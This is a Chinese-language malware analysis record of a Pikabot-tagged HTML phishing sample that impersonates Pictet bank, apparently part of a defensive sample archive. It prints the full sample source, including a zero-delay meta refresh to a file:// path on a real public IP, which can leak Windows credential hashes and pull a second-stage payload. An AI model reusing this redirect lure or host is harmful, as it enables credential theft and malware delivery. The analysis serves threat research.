# [sample] Web_202402_Pikabot_PictetSwissBank_ZeroJS_MetaRefreshSMB_HTML_f9cb5a9e（仿瑞士百达银行零脚本 HTML 经 meta Refresh 跳转裸 IP file:// SMB 实样）

* **攻击类型**：零脚本 HTML 走私与跨协议凭据/载荷投递（仿冒私人银行 HTML 标题 + 无 JS `<meta http-equiv="Refresh">` 强制跳转公网裸 IP `file://` SMB/WebDAV 路径）
* **活跃时间与地区**：2024-02-27（MalwareBazaar 首次捕获）· 仿冒总部位于瑞士日内瓦的瑞士百达私人银行 `pictet.com` · 极简纯静态 HTML 体积仅 471 字节
* **涉事软件与样本**：伪装品牌为瑞士百达私人银行（`pictet[.]com`）；MalwareBazaar 情报家族标签为 `Pikabot`（归一化归类 `Pikabot-ZeroJS-MetaRefresh-HTML`）；原始情报关联文件名 `VOLUPTAS0M.html`；远程裸 IP `file://` 跳转目标为 `file://85[.]239[.]33[.]149/naams/p3aV[.]txt`；SHA-256 `f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827`；本地样本总库路径 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Pikabot-ZeroJS-MetaRefresh-HTML_f9cb5a9eedc3_f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Pikabot-ZeroJS-MetaRefresh-HTML_f9cb5a9eedc3c79d.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：极简零脚本 HTML 附件投递与银行品牌标题伪装

* **行为序列与强迫交互**：
  1. 攻击者通过邮件或文件投递仅 `471` 字节的纯静态 HTML 附件（`VOLUPTAS0M.html`）。
  2. 文件正文完全不包含任何 `<script>` 标签、JavaScript 代码或 `<input type="password">` 表单控件，仅将 `<title>` 设为瑞士私人银行域名 `pictet.com`，并在 `<body>` 中填入一段无害拉丁语假文（Lorem Ipsum 变体），以此绕过聚焦检测混淆脚本或密码输入表单的静态安全网关。
* **真实诱骗原话 / 界面文案**：

> **【HTML 标题与正文填充文案】**
> * `"pictet.com"`（HTML `<title>` 标签仿冒瑞士百达私人银行品牌名）
> * `"Molestiae quo explicabo ducimus iusto quaerat. Eum sint debitis voluptas cumque. Noobis excepturi sint veritatis sint temporibus. Quos autem qui atque magnam beatae laboriosam labore."`（正文伪装填充的拉丁语无意义占位文本）

#### 阶段 2：零延迟 `meta Refresh` 自动跨协议跳转裸 IP 共享路径

* **行为序列与强迫交互**：
  1. 受害者双击在浏览器中打开该本地 HTML 文件的瞬间（`content="0"`），浏览器自动解析并执行 `<body>` 内的标准元刷新标签 `<meta http-equiv="Refresh" content="0; url='file://85.239.33.149/naams/p3aV.txt'" />`。
  2. 整个过程无需受害者点击任何按钮或输入任何字符，浏览器直接向公网裸 IP `85[.]239[.]33[.]149` 发起 `file://` 协议访问请求，指向远程共享目录 `/naams/p3aV.txt`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体交互话术（页面零交互即完成瞬时重定向）。

#### 阶段 3：触发远程 SMB/WebDAV 认证交互与二阶段载荷引导（技术外延边界）

* **行为序列与强迫交互**：
  1. 在 Windows 环境下，当浏览器或系统资源管理器尝试解析公网裸 IP 的 `file://85.239.33.149/...` UNC/SMB 或 WebDAV 共享路径时，操作系统可向目标服务器自动发起 SMB/WebDAV 认证握手，从而存在泄露本机 Net-NTLMv2 凭据哈希并进一步访问或拉取二阶段远端文件（`p3aV.txt` 及关联 `Pikabot` 载荷）的风险。
  2. 注：本地 471 字节静态 HTML 本体仅含 `file://` 跳转声明，不包含认证回连载荷或二阶段执行文件。
* **真实诱骗原话 / 界面文案**：本地单页 HTML 样本未包含二阶段页面文案。

---

### 真实样本静态逆向与代码对抗特征

* **471 字节全明文零脚本 `meta Refresh` 完整源码**：整份样本共 15 行，文件头魔数为 `0x3c21444f`（`<!DO`），无任何 `<script>` 与表单节点，仅以单行 `<meta http-equiv="Refresh">` 触发跨协议重定向：

```html
<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>pictet.com</title>
</head>
<body>

  <meta http-equiv="Refresh" content="0; url='file://85.239.33.149/naams/p3aV.txt'" />

  <div>Molestiae quo explicabo ducimus iusto quaerat. Eum sint debitis voluptas cumque. Noobis excepturi sint veritatis sint temporibus. Quos autem qui atque magnam beatae laboriosam labore.</div>

</body>
</html>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页分析报告（本案为 MalwareBazaar 在野捕获单包实样本地静态逆向归档）
* **真实下载样本**：
  * MalwareBazaar 在野捕获实样（捕获日期 `2024-02-27`，SHA-256：`f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827`）
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Pikabot-ZeroJS-MetaRefresh-HTML_f9cb5a9eedc3_f9cb5a9eedc3c79d2afe504f8ee16b681b06ee1cb2c79ec086b73e645b067827.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Pikabot-ZeroJS-MetaRefresh-HTML_f9cb5a9eedc3c79d.html`
